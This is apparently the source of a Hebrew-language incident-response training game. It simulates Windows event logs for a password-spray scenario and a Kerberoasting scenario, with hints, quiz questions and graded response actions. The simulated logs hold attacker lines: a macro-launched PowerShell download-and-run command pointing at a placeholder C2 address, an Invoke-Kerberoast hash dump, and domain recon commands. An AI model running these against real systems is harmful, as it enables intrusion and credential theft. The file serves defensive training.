      hint1: 'קבצו את הכשלונות (4625) לפי כתובת המקור. כתובת אחת עם המון כשלונות על המון שמות?',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4625} | Group-Object { $_.Properties[19].Value } -NoElement | Sort-Object Count -Descending" },
    { key: 'success', lane: 'initial-access', title: 'ההצלחה', mitre: ['T1078', 'Valid Accounts'],
      text: v => `${v.atkIp} הצליח להיכנס כ-avi.friedman: כניסה ברשת (סוג 3, NTLM) ואז RDP (סוג 10) ב-${v.T.success}, מהמחשב ${v.atkHost}.`,
      hint1: 'חפשו כניסה מוצלחת (4624) מאותה כתובת. ב-4624 הכתובת היא השדה ה-18 (Properties[18]).',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4624} | Where-Object { $_.Properties[18].Value -notmatch '^(192\\.168\\.|-|127\\.)' } | Format-Table TimeCreated, MachineName, @{n='User';e={$_.Properties[5].Value}}, @{n='Type';e={$_.Properties[8].Value}}, @{n='IP';e={$_.Properties[18].Value}} -AutoSize" },
    { key: 'weakacct', lane: 'cause', title: 'חשבון רדום', mitre: null, ad: { sam: 'avi.friedman', props: ['PasswordLastSet', 'PasswordNeverExpires'] },
      text: () => 'ל-avi.friedman סיסמה בת כ-200 יום עם PasswordNeverExpires, והחשבון לא היה בשימוש חודשים (אין לו שום פעילות ביומנים לפני הבוקר). סיסמה ישנה וצפויה בחשבון שאיש לא שם לב אליו.',
      hint1: 'מה מיוחד בחשבון שנפרץ? בדקו ב-AD מתי הוחלפה הסיסמה ואם היא בכלל פגה.',
      hint2: 'Get-ADUser avi.friedman -Properties PasswordLastSet, PasswordNeverExpires, LastLogonDate, Description' },
    { key: 'discovery', lane: 'discovery', title: 'סיור', mitre: ['T1087.002', 'Domain Account Discovery'], need: 2,
      text: v => `מ-${v.T.recon}, כ-avi.friedman ב-RDS01: whoami /all, net group "Domain Admins" /domain, nltest /dclist ו-net view \\\\FS01. התוקף בודק מי הוא, מי המנהלים, איפה בקרי התחום ומה יש בשרת הקבצים.`,
      hint1: 'RDS01 רושם יצירת תהליכים (4688) עם שורת הפקודה. מה avi.friedman הריץ שם?',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4688; Data='avi.friedman'} | Select-Object TimeCreated, @{n='Cmd';e={$_.Properties[8].Value}}" },
    { key: 'lateral', lane: 'collection', title: 'קבצי השכר', mitre: ['T1039', 'Data from Network Shared Drive'],
      text: v => `ב-${v.T.fs} avi.friedman ניגש מ-RDS01 (192.168.10.40) לשיתוף Finance ב-FS01 וקרא את Salaries-2026-Q3.xlsx, Bonuses-2026.xlsx ו-Budget-2027-draft.xlsx. ההרשאה הגיעה מ-DU (Domain Users): השיתוף פתוח לכולם.`,
      hint1: 'האם התוקף הגיע לשרתים אחרים? FS01 רושם גישה לשיתופים (5140) ולקבצים (5145).',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=5140,5145; Data='avi.friedman'} | Format-List TimeCreated, Message" },
    { key: 'exposure', lane: 'cause', title: 'הדלת הפתוחה', mitre: ['T1133', 'External Remote Services'],
      text: v => `RDS01 חשוף לאינטרנט: כלל NAT 23 מעביר את פורט 3389 ישר אליו, "זמנית" לספק Integrat, מיוני 2025. כך גם vendor.ext מתחבר כל בוקר ב-05:30 מ-${v.vendorIp}, וכך הגיע התוקף.`,
      hint1: 'איך כתובת מהאינטרנט בכלל מגיעה ל-RDS01? בדקו את כללי ה-NAT שנאספו מחומת האש.',
      hint2: 'Get-Content C:\\IR\\FW\\nat-rules.txt' },
  ],
  findings: v => [
    { id: 'type', q: 'איזו מתקפה זו?', opts: ['Brute force: הרבה סיסמאות על משתמש אחד', 'Password spray: מעט סיסמאות על הרבה משתמשים', 'Credential stuffing מדליפה', 'Pass-the-Hash'], ans: 1, explain: `${v.names.length} שמות, שני ניסיונות לכל אחד, מכתובת אחת. זה בדיוק מה שמאפשר לתוקף לא להפעיל נעילה.` },
    { id: 'acct', q: 'איזה חשבון נפרץ?', opts: ['vendor.ext', 'avi.friedman', 'Administrator', 'dan.peretz'], ans: 1, explain: 'הכניסה המוצלחת מ-' + v.atkIp + ' היא של avi.friedman. vendor.ext הוא הספק, מכתובת אחרת ובשעה הקבועה שלו.' },
    { id: 'ip', q: 'מאיזו כתובת הגיע התוקף?', opts: [v.vendorIp, v.atkIp, '192.168.10.40', '192.168.30.55'], ans: 1, explain: `${v.vendorIp} היא של הספק. 192.168.10.40 היא RDS01 עצמו (משם התוקף המשיך ל-FS01).` },
    { id: 'after', q: 'מה התוקף עשה אחרי הכניסה? (סמנו את כל מה שנכון)', multi: true, opts: ['סיור בדומיין (whoami, net group, nltest)', 'קריאת קבצים בשיתוף Finance ב-FS01', 'יצירת משתמש חדש', 'הצפנת קבצים', 'מחיקת יומנים'], ans: [0, 1], explain: 'אין 4720 (משתמש חדש), אין 1102 (מחיקת יומן) ואין סימני הצפנה. יש 4688 של סיור ו-5145 על קבצי השכר.' },
    { id: 'root', q: 'מה שורש הבעיה?', opts: ['רק סיסמה חלשה', 'RDP חשוף לאינטרנט, יחד עם חשבון רדום עם סיסמה ישנה שלא פגה', 'הספק נפרץ', 'תקלה בחומת האש'], ans: 1, explain: 'סיסמה חלשה לבדה לא מספיקה אם אי אפשר להגיע לשרת. הכלל "הזמני" הוא הדלת, והחשבון הרדום הוא המפתח.' },
    { id: 'privacy', q: 'קבצי שכר נקראו. מה נכון?', opts: ['לא נורא, הם רק נקראו', 'צריך לערב את ההנהלה והגורם האחראי על הגנת הפרטיות, כדי לבדוק חובת דיווח', 'רק אם הקבצים הוצפנו', 'מספיק למחוק את הקבצים'], ans: 1, explain: 'חשיפה של מידע אישי (שכר) היא אירוע אבטחה בפני עצמו, גם בלי הצפנה או מחיקה.' },
  ],
  actions: (v, run) => [
    { id: 'disable-avi', group: 'ps', label: 'השבתת avi.friedman', cmd: 'Disable-ADAccount -Identity avi.friedman', check: run => off(run, 'avi.friedman'), grade: 'required', why: 'החשבון בידי התוקף. השבתה עוצרת כניסות חדשות.' },
    { id: 'reset-avi', group: 'ps', label: 'איפוס הסיסמה של avi.friedman', cmd: PWD('avi.friedman'), check: run => run.pwdResets('avi.friedman') > 0, grade: 'good', why: 'הסיסמה ידועה לתוקף. גם אם החשבון יחזור לשימוש, לא עם הסיסמה הזו.' },
    { id: 'kill', group: 'edr', label: 'ניתוק הסשן של avi.friedman ב-RDS01', grade: 'required', cost: 2, apply: run => { run.addEvent(run.ev(4634, 'RDS01', 0, { TargetUserName: 'avi.friedman', LogonType: '10' })); }, reply: 'הסשן נותק. ב-RDS01 נרשם 4634 (יציאה, סוג 10).', why: 'השבתת חשבון לא מנתקת סשן RDP קיים. התוקף עדיין היה בפנים.' },
    { id: 'nat', group: 'net', label: 'סגירת כלל ה-NAT 23 (3389 ל-RDS01)', grade: 'required', cost: 2, reply: 'הכלל הושבת. הספק יקבל גישה דרך ה-VPN עם MFA.', why: 'זה שורש הבעיה. כל עוד 3389 פתוח לאינטרנט, הריסוס הבא כבר בדרך.' },
    { id: 'block', group: 'net', label: `חסימת ${v.atkIp} בחומת האש`, grade: 'good', cost: 1, why: 'שימושי, אבל תוקף מחליף כתובת בשניות. זה לא תחליף לסגירת הפורט.' },
    { id: 'block-vendor', group: 'net', label: `חסימת ${v.vendorIp} בחומת האש`, grade: 'harmful', cost: 1, why: `${v.vendorIp} היא של הספק Integrat, שמתחבר כל בוקר ב-05:30 לעבודה מתוכננת. החסימה עוצרת אותו ולא את התוקף.` },
    { id: 'lock-all', group: 'ps', label: 'השבתה גורפת של כל החשבונות שהופיעו בריסוס', grade: 'harmful', cost: 3, apply: run => { for (const n of run.v.names) { const u = U(run, n); if (u && n !== 'Administrator') u.enabled = false; } run.syncAD(); }, reply: 'כ-23 חשבונות הושבתו. העובדים לא יוכלו להתחבר בבוקר.', why: 'רוב החשבונות האלה לא נפרצו: הניסיונות עליהם נכשלו. השבתה גורפת משביתה את החברה ולא מוסיפה הגנה.' },
    { id: 'isolate-rds', group: 'edr', label: 'בידוד RDS01 מהרשת', grade: 'neutral', cost: 2, why: 'אפשרי, אבל אחרי ניתוק הסשן, השבתת החשבון וסגירת הפורט, הבידוד בעיקר משבית את מי שעובד על השרת.' },
    { id: 'scan', group: 'edr', label: 'סריקת EDR מלאה ל-RDS01', grade: 'good', cost: 3, reply: 'לא נמצאו קבצים זרים. התוקף השתמש רק בכלים מובנים של Windows.', why: 'צריך לוודא שהתוקף לא השאיר כלי או דרך חזרה.' },
    { id: 'share-acl', group: 'comm', label: 'משימה: לתקן את ההרשאות על \\\\FS01\\Finance (Domain Users: Read)', grade: 'good', cost: 1, why: 'בלי ההרשאה הפתוחה, החשבון של איש מכירות לא היה מגיע לקבצי השכר.' },
    { id: 'privacy', group: 'comm', label: 'עדכון ההנהלה והגורם האחראי על הגנת הפרטיות', grade: 'good', cost: 2, why: 'קבצי שכר נחשפו. ההחלטה על דיווח היא לא של צוות ה-IT לבד.' },
    { id: 'disable-dan', group: 'ps', label: 'השבתת dan.peretz', cmd: 'Disable-ADAccount -Identity dan.peretz', check: run => off(run, 'dan.peretz'), grade: 'required', onlyAfter: 'respray', why: 'dan.peretz נפרץ בריסוס השני, אחרי שהפורט נשאר פתוח.' },
  ],
  after(run) {
    const v = run.v, out = [], natClosed = run.didAction('nat');
    if (!natClosed) {
      const evs = []; let m = 6;
      const names = ['dan.peretz', 'gili.shani', 'omer.tal', 'admin', 'test', 'tal.vardi', 'hila.peled', 'oren.shalev', 'reception', 'scanner', 'yael.harari', 'adi.levin'];
      for (const n of names) {
        if (n === 'dan.peretz') { evs.push(run.ev(4776, 'DC01', m, { TargetUserName: n, Workstation: v.atkHost, Status: '0x0' })); evs.push(run.ev(4624, 'RDS01', m + 0.3, RDP('RDS01', n, v.atkHost, v.atkIp2))); }
        else { evs.push(run.ev(4625, 'RDS01', m, { SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0', TargetUserName: n, TargetDomainName: '', Status: '0xc000006d', FailureReason: '%%2313', SubStatus: U(run, n) ? '0xc000006a' : '0xc0000064', LogonType: '3', LogonProcessName: 'NtLmSsp ', AuthenticationPackageName: 'NTLM', WorkstationName: v.atkHost, ProcessName: '-', IpAddress: v.atkIp2 })); }
        m += 0.15;
      }
      out.push({ key: 'respray', text: `כעבור עשרים דקות: ריסוס חדש, הפעם מ-${v.atkIp2}, והצליח על dan.peretz (חשבון שמעולם לא היה בשימוש, עם הסיסמה הראשונית). פורט 3389 עדיין פתוח לאינטרנט.`, events: evs });
    }
    if (!off(run, 'avi.friedman') && !run.pwdResets('avi.friedman')) out.push({ key: 'avi-back', text: `התוקף חזר עם הסיסמה של avi.friedman${natClosed ? ' דרך ה-VPN, שגם בו החשבון לא היה חסום' : ''}. החשבון עדיין פעיל עם אותה סיסמה.`, events: [run.ev(4624, 'RDS01', 9, RDP('RDS01', 'avi.friedman', v.atkHost, natClosed ? '10.250.0.23' : v.atkIp2))] });
    return out;
  },
  debrief: v => ({
    verdict: 'פריצה אמיתית: ריסוס סיסמאות על RDP חשוף, חשבון רדום נפרץ, וקבצי שכר נקראו.',
    story: [['2025-06', 'כלל NAT "זמני" פותח את 3389 של RDS01 לאינטרנט עבור ספק.'], [v.T.vendor, `vendor.ext מתחבר כרגיל מ-${v.vendorIp} (לגיטימי).`], [v.T.start, `ריסוס מ-${v.atkIp}: ${v.names.length} שמות, שני סבבים.`], [v.T.success, 'avi.friedman (סיסמה בת 200 יום) נפרץ, כניסת RDP.'], [v.T.recon, 'סיור: whoami, net group, nltest, net view.'], [v.T.fs, 'מ-RDS01 ל-FS01: קבצי שכר ותקציב בשיתוף Finance.'], ['06:10', 'ההתראה.']],
    lessons: ['ריסוס סיסמאות לא מפעיל נעילה. מזהים אותו בקיבוץ: כתובת אחת, הרבה שמות, מעט ניסיונות לכל שם.', 'SubStatus 0xC0000064 הוא שם משתמש שלא קיים, ו-0xC000006A הוא סיסמה שגויה לשם קיים. התוקף למד אילו שמות אמיתיים.', 'אחרי הצלחה: שואלים מה החשבון עשה (4688), לאן הגיע (4624 בשרתים אחרים) ומה ראה (5140/5145).', 'סוגרים את הדלת, לא רק את החשבון: חשיפה של RDP לאינטרנט היא שורש הבעיה.', 'חשבונות רדומים וסיסמאות שלא פגות הם מטרה מועדפת. בודקים אותם באופן קבוע (Search-ADAccount -AccountInactive).'],
    mitre: [['T1133', 'External Remote Services'], ['T1110.003', 'Password Spraying'], ['T1078', 'Valid Accounts'], ['T1087.002', 'Domain Account Discovery'], ['T1039', 'Data from Network Shared Drive']],
  }),
};

/* ======================================================================== 3. Kerberoasting */
const roast = {
  id: 'roast', n: 3, title: 'כרטיס ב-RC4', level: 2, levelLabel: 'מתקדמים', minutes: 30,
  sub: 'משתמש חדש הופיע בלילה בקבוצת Domain Admins. מי יצר אותו, ואיך?',
  alertAt: [8, 5], par: 28,
  autoFound: ['daadd'],
  vars(r) { return { c2: '198.51.100.' + r.int(60, 89), doc: 'Price_Offer_' + r.int(1000, 9999) + '.docm', tmp: 'tmp' + rid(r, 4) + '.tmp' }; },
  brief: v => ({
    from: 'מייל התראות של ה-SIEM', channel: 'נשלח ב-02:15, נקרא ב-08:05',
    text: ['ההתראה נשלחה בלילה ונקראה רק עכשיו: חשבון חדש בשם helpdesk.adm נוסף לקבוצת Domain Admins ב-02:14.', 'אף אחד בצוות לא מכיר את החשבון. מי יצר אותו, איך השיג הרשאות לזה, ומאיפה זה התחיל?'],
    alert: { rule: 'Member added to privileged group', severity: 'קריטית', host: 'DC01', time: '02:14', details: [['קבוצה', 'Domain Admins'], ['חבר חדש', 'CN=Helpdesk Admin,CN=Users,DC=corp,DC=local'], ['אירוע', '4728']] },
  }),
  env: v => [['שרתים שמעבירים יומנים ל-SOC01', 'DC01, DC02, FS01, MBX2, MBX3, RDS01'], ['תחנות עבודה', 'לא מעבירות יומנים. אפשר לשאול אותן ישירות: Get-WinEvent -ComputerName'], ['SQL01', 'לא מעביר יומנים']],
  build(w, v) {
    const r = w.r; v.T = {};
    w.noise(-2, w.t(9, 30));
    const svc = w.user('svc-sql');
    svc.pwdLastSet = new Date(2017, 2, 14, 10, 22, 41); svc.description = 'SQL Server service account (installed by integrator, 2017)'; svc.spn = ['MSSQLSvc/sql01.corp.local:1433', 'MSSQLSvc/sql01.corp.local']; svc.created = new Date(2017, 2, 14, 10, 20, 2);
    w.addMember('Domain Admins', 'svc-sql');
    const bk = w.user('svc-backup'); bk.spn = ['MSSQLSvc/bkp01.corp.local:1433'];
    w.addUser({ sam: 'scan.svc', display: 'Scanner Service', ou: 'OU=Service Accounts,DC=corp,DC=local', description: 'Konica MFP SCAN-02 - scan to folder', pwdNeverExpires: true, pwdLastSet: w.t(9, 0, 0, -600), memberOf: ['Service-Accounts'] });
    /* the scanner: an old device that still asks for RC4 tickets, a single service, all day (normal here) */
    for (const day of [-2, -1, 0]) for (let k = 0; k < 4; k++) { const t = w.t(r.int(8, 17), r.int(0, 59), r.int(0, 59), day); if (t <= w.t(8, 5)) w.emit(4769, 'DC01', t, { TargetUserName: 'scan.svc@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: 'FS01$', ServiceSid: w.sid('FS01$'), TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '192.168.30.200', Status: '0x0', LogonGuid: IR.guid(r), TransmittedServices: '-' }); }
    /* yesterday 13:58: maya.bar opens a "price offer" with a macro, on WS-SALES-01 */
    const ps1 = `IEX (New-Object Net.WebClient).DownloadString('http://${v.c2}/a.ps1')`;
    const t0 = w.t(13, 58, 21, -1); v.T.doc = hm(t0);
    w.emit(4688, 'WS-SALES-01', t0, PROC('maya.bar', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', `"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\maya.bar\\Downloads\\${v.doc}" /o ""`, 'C:\\Windows\\explorer.exe'), 'patient0');
    w.emit(4688, 'WS-SALES-01', w.at(t0, 0, 34), PROC('maya.bar', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe -nop -w hidden -enc ' + enc16(ps1), 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE'), 'patient0');
    w.emit(4104, 'WS-SALES-01', w.at(t0, 0, 35), SB(ps1, r), 'patient0');
    /* the same mail went to hila.peled: she opened it at 14:05 (found only by asking her workstation) */
    const th = w.t(14, 5, 40, -1);
    w.emit(4688, 'WS-SALES-04', th, PROC('hila.peled', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', `"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\hila.peled\\Downloads\\${v.doc}" /o ""`, 'C:\\Windows\\explorer.exe'), 'scope');
    w.emit(4688, 'WS-SALES-04', w.at(th, 0, 29), PROC('hila.peled', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe -nop -w hidden -enc ' + enc16(ps1), 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE'), 'scope');
    /* 14:20: Kerberoasting from maya's workstation */
    const tk = w.t(14, 20, 52, -1);
    w.emit(4104, 'WS-SALES-01', tk, SB(`Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash | Out-File -Encoding ascii C:\\Users\\maya.bar\\AppData\\Local\\Temp\\${v.tmp}`, r), 'patient0');
    let t = w.at(tk, 0, 2); v.T.roast = hm(t);
    for (const [acct, spnHost] of [['svc-backup', 'BKP01'], ['svc-sql', 'SQL01'], ['svc-web', 'WEB01']]) { w.emit(4769, 'DC01', t, { TargetUserName: 'maya.bar@CORP.LOCAL', TargetDomainName: 'CORP.LOCAL', ServiceName: acct, ServiceSid: w.sid(acct), TicketOptions: '0x40810000', TicketEncryptionType: '0x17', IpAddress: '192.168.30.52', Status: '0x0', LogonGuid: IR.guid(r), TransmittedServices: '-' }, 'roast'); t = w.at(t, 0, 1); }
    /* 01:58: svc-sql, whose password was cracked offline, signs in from maya's workstation */
    const tn = w.t(1, 58, 13); v.T.svc = hm(tn);
    w.emit(4768, 'DC01', tn, { TargetUserName: 'svc-sql', ServiceName: 'krbtgt', ServiceSid: w.sid('krbtgt'), TicketOptions: '0x40810010', Status: '0x0', TicketEncryptionType: '0x12', PreAuthType: '2', IpAddress: '192.168.30.52' }, 'svcanom');
    w.emit(4624, 'DC01', w.at(tn, 13, 27), NET_KRB('svc-sql', '192.168.30.52'), 'svcanom');
    w.emit(4672, 'DC01', w.at(tn, 13, 27), { SubjectUserName: 'svc-sql', PrivilegeList: DA_PRIVS });
    svc.lastLogon = w.at(tn, 13, 27);
    /* 02:12: the back door */
    const tu = w.t(2, 12, 5); v.T.user = hm(tu);
    const adm = w.addUser({ sam: 'helpdesk.adm', display: 'Helpdesk Admin', ou: 'CN=Users', created: tu, pwdLastSet: w.at(tu, 0, 20), lastLogon: w.t(2, 25, 40) });
    w.emit(4720, 'DC01', tu, { SubjectUserName: 'svc-sql', TargetUserName: 'helpdesk.adm', SamAccountName: 'helpdesk.adm', DisplayName: 'Helpdesk Admin', UserPrincipalName: 'helpdesk.adm@corp.local', PrivilegeList: '-' }, 'newuser');
    w.emit(4724, 'DC01', w.at(tu, 0, 20), { SubjectUserName: 'svc-sql', TargetUserName: 'helpdesk.adm' }, 'newuser');
    w.emit(4722, 'DC01', w.at(tu, 0, 21), { SubjectUserName: 'svc-sql', TargetUserName: 'helpdesk.adm' }, 'newuser');
    const tg = w.t(2, 14, 31); v.T.da = hm(tg);
    w.addMember('Domain Admins', 'helpdesk.adm');
    w.emit(4728, 'DC01', tg, { SubjectUserName: 'svc-sql', MemberName: adm.dn, TargetUserName: 'Domain Admins' }, 'daadd');
    /* 02:19-02:40: the new admin on the domain controller */
    const ta = w.t(2, 19, 2);
    w.emit(4624, 'DC01', ta, NET_KRB('helpdesk.adm', '192.168.30.52'), 'dcaccess');
    w.emit(4672, 'DC01', ta, { SubjectUserName: 'helpdesk.adm', PrivilegeList: DA_PRIVS });
    const tr = w.t(2, 25, 40); v.T.rdp = hm(tr);
    w.emit(4624, 'DC01', tr, RDP('DC01', 'helpdesk.adm', 'WS-SALES-01', '192.168.30.52'), 'dcaccess');
    w.emit(4672, 'DC01', tr, { SubjectUserName: 'helpdesk.adm', PrivilegeList: DA_PRIVS });
    w.emit(4104, 'DC01', w.t(2, 31, 10), SB('Get-ADUser -Filter * -Properties * | Export-Csv C:\\Windows\\Temp\\u.csv -NoTypeInformation', r), 'dcaccess');
    w.emit(4104, 'DC01', w.t(2, 33, 2), SB('Get-ADComputer -Filter * -Properties IPv4Address,OperatingSystem | Export-Csv C:\\Windows\\Temp\\c.csv -NoTypeInformation', r), 'dcaccess');
    w.emit(4634, 'DC01', w.t(2, 40, 18), { TargetUserName: 'helpdesk.adm', LogonType: '10' });
    /* this morning, ordinary admin work: a new employee */
    const te = w.t(7, 52, 30);
    const ron = w.addUser({ sam: 'ron.azoulay', display: 'Ron Azoulay', ou: 'OU=Sales,OU=Staff,DC=corp,DC=local', department: 'Sales', title: 'Sales Rep', created: te, pwdLastSet: te, mustChange: true, memberOf: ['Sales-Users', 'All-Staff', 'VPN-Users'] });
    w.emit(4720, 'DC01', te, { SubjectUserName: 'eli.katz', TargetUserName: 'ron.azoulay', SamAccountName: 'ron.azoulay', DisplayName: 'Ron Azoulay', UserPrincipalName: 'ron.azoulay@corp.local', PrivilegeList: '-' });
    w.emit(4722, 'DC01', w.at(te, 0, 4), { SubjectUserName: 'eli.katz', TargetUserName: 'ron.azoulay' });
    w.emit(4728, 'DC01', w.at(te, 0, 40), { SubjectUserName: 'eli.katz', MemberName: ron.dn, TargetUserName: 'Sales-Users' });
    w.emit(4728, 'DC01', w.at(te, 0, 52), { SubjectUserName: 'eli.katz', MemberName: ron.dn, TargetUserName: 'All-Staff' });
    w.emit(4728, 'DC01', w.t(8, 1, 15), { SubjectUserName: 'shimi.admin', MemberName: ron.dn, TargetUserName: 'VPN-Users' });
  },
  clues: [
    { key: 'daadd', lane: 'privilege-escalation', title: 'Domain Admin חדש', mitre: ['T1098', 'Account Manipulation'],
      text: v => `ב-${v.T.da} helpdesk.adm נוסף ל-Domain Admins (4728). ההתראה שקיבלתם.`, hint1: '', hint2: '' },
    { key: 'newuser', lane: 'persistence', title: 'מי יצר את החשבון', mitre: ['T1136.002', 'Create Account: Domain Account'],
      text: v => `helpdesk.adm נוצר ב-${v.T.user} (4720), קיבל סיסמה והופעל. מי שיצר אותו והוסיף אותו לקבוצה הוא svc-sql, חשבון השירות של SQL.`,
      hint1: 'אירוע 4720 (יצירת משתמש) ואירוע 4728 שומרים את מי שביצע את הפעולה: SubjectUserName.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4720,4728} | Format-Table TimeCreated, Id, @{n='By';e={ if ($_.Id -eq 4728) { $_.Properties[6].Value } else { $_.Properties[4].Value } }}, @{n='Target';e={$_.Properties[0].Value}}, @{n='Group';e={ if ($_.Id -eq 4728) { $_.Properties[2].Value } }} -AutoSize" },
    { key: 'svcda', lane: 'cause', title: 'למה דווקא svc-sql', mitre: null, ad: { sam: 'svc-sql', group: 'Domain Admins' },
      text: () => 'svc-sql חבר ב-Domain Admins. חשבון שירות עם הרשאות מנהל דומיין: מי שמשיג את הסיסמה שלו מקבל את הדומיין.',
      hint1: 'איך חשבון שירות של SQL יכול להוסיף חברים ל-Domain Admins? בדקו לאילו קבוצות הוא שייך.',
      hint2: 'Get-ADPrincipalGroupMembership svc-sql | Select-Object Name' },
    { key: 'oldpwd', lane: 'cause', title: 'סיסמה מ-2017', mitre: null, ad: { sam: 'svc-sql', props: ['PasswordLastSet', 'servicePrincipalName'] },
      text: () => 'הסיסמה של svc-sql לא הוחלפה מאז מרץ 2017, ויש לו SPN (MSSQLSvc/sql01). חשבון עם SPN מאפשר לכל משתמש בדומיין לבקש כרטיס שמוצפן בסיסמה שלו, ולפצח אותו בשקט במחשב אחר.',
      hint1: 'מה מיוחד בחשבון svc-sql מעבר לקבוצות? בדקו את גיל הסיסמה ואת ה-SPN.',
      hint2: 'Get-ADUser svc-sql -Properties PasswordLastSet, servicePrincipalName, Description' },
    { key: 'roast', lane: 'credential-access', title: 'כרטיסים ב-RC4', mitre: ['T1558.003', 'Kerberoasting'], need: 2,
      text: v => `אתמול ב-${v.T.roast} ביקשה התחנה 192.168.30.52 (maya.bar) כרטיסי שירות בהצפנת RC4 (0x17) לשלושה חשבונות שירות בתוך שתי שניות: svc-backup, svc-sql ו-svc-web. זה Kerberoasting. RC4 מהסורק SCAN-02 הוא דבר אחר: כרטיס אחד לשירות אחד, כל יום.`,
      hint1: 'Kerberoasting משאיר 4769 (כרטיס שירות) עם הצפנה חלשה: TicketEncryptionType 0x17 (RC4).',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4769} | Where-Object { $_.Properties[5].Value -eq '0x17' } | Select-Object TimeCreated, @{n='User';e={$_.Properties[0].Value}}, @{n='Service';e={$_.Properties[2].Value}}, @{n='IP';e={$_.Properties[6].Value}}" },
    { key: 'svcanom', lane: 'lateral-movement', title: 'svc-sql ממקום לא צפוי', mitre: ['T1078.002', 'Valid Accounts: Domain Accounts'],
      text: v => `ב-${v.T.svc} svc-sql ביקש TGT מ-192.168.30.52, תחנת מכירות. בדרך כלל הוא מתחבר רק מ-SQL01 (192.168.10.21). הסיסמה שפוצחה בשימוש.`,
      hint1: 'מאיפה svc-sql מתחבר בדרך כלל, ומאיפה בלילה? חפשו את בקשות ה-TGT (4768) שלו.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4768; Data='svc-sql'} | Select-Object TimeCreated, @{n='IP';e={$_.Properties[9].Value}}" },
    { key: 'patient0', lane: 'execution', title: 'איך זה התחיל', mitre: ['T1204.002', 'User Execution: Malicious File'],
      text: v => `192.168.30.52 היא WS-SALES-01 של maya.bar. אתמול ב-${v.T.doc} WINWORD פתח את ${v.doc} והריץ PowerShell מוסתר עם פקודה מקודדת שהורידה סקריפט מ-${v.c2}. ב-14:20 רץ שם Invoke-Kerberoast.`,
      hint1: 'למי שייכת 192.168.30.52? אחרי שמוצאים, שואלים את התחנה עצמה: היא לא מעבירה יומנים.',
      hint2: "Get-WinEvent -ComputerName WS-SALES-01 -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational'; Id=4104} | Format-List TimeCreated, Message" },
    { key: 'dcaccess', lane: 'discovery', title: 'מה עשה המנהל החדש', mitre: ['T1087.002', 'Domain Account Discovery'], need: 2,
      text: v => `helpdesk.adm התחבר ל-DC01 (ב-${v.T.rdp} גם ב-RDP מ-WS-SALES-01) וייצא את כל המשתמשים והמחשבים לקבצי CSV ב-C:\\Windows\\Temp.`,
      hint1: 'מה helpdesk.adm עשה אחרי שקיבל הרשאות? חפשו את הכניסות שלו ל-DC01 ואת סקריפטי ה-PowerShell שהריץ שם.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; ProviderName='Microsoft-Windows-PowerShell'; Id=4104; StartTime=(Get-Date).AddHours(-8)} | Format-List TimeCreated, MachineName, Message" },
    { key: 'scope', lane: 'initial-access', title: 'עוד נמענת', mitre: ['T1566.001', 'Phishing: Spearphishing Attachment'],
      text: v => `אותו מסמך נפתח גם ב-WS-SALES-04 של hila.peled אתמול ב-14:05, עם אותה פקודת PowerShell. יש לתוקף עוד דריסת רגל.`,
      hint1: 'מייל פישינג נשלח בדרך כלל לכמה אנשים. בדקו תחנות נוספות במכירות: מי עוד פתח את המסמך?',
      hint2: "Get-WinEvent -ComputerName WS-SALES-04 -FilterHashtable @{LogName='Security'; Id=4688} | Where-Object { $_.Properties[13].Value -match 'WINWORD' } | Format-List TimeCreated, Message" },
  ],
  findings: v => [
    { id: 'how', q: 'איך התוקף השיג הרשאות Domain Admin?', opts: ['ניחש את הסיסמה של Administrator', 'Kerberoasting: פיצח את הסיסמה של svc-sql, שהיה חבר ב-Domain Admins', 'DCSync', 'ניצל חולשה ב-Exchange'], ans: 1, explain: 'כרטיסי RC4 לחשבונות השירות, ואחריהם svc-sql מתחבר מהתחנה של maya ויוצר מנהל חדש.' },
    { id: 'p0', q: 'מאיזו תחנה התחילה המתקפה?', opts: ['SQL01', 'WS-SALES-01 של maya.bar', 'WS-IT-02 של eli.katz', 'DC01'], ans: 1, explain: '192.168.30.52 מופיעה בבקשות הכרטיסים, ב-TGT של svc-sql וב-RDP של helpdesk.adm.' },
    { id: 'entry', q: 'מה הייתה נקודת הכניסה?', opts: ['מסמך Word עם מאקרו שהריץ PowerShell מוסתר', 'RDP חשוף', 'כונן USB', 'VPN'], ans: 0, explain: `WINWORD.EXE כתהליך אב של powershell.exe -nop -w hidden -enc הוא סימן מובהק למאקרו זדוני.` },
    { id: 'which', q: 'אילו מהשינויים הבאים עשה התוקף? (סמנו הכל)', multi: true, opts: ['יצירת helpdesk.adm', 'הוספת helpdesk.adm ל-Domain Admins', 'יצירת ron.azoulay', 'הוספת ron.azoulay ל-VPN-Users'], ans: [0, 1], explain: 'את ron.azoulay יצר eli.katz מה-Helpdesk ב-07:52, והוסיף אותו shimi.admin. עובד חדש, לא תוקף.' },
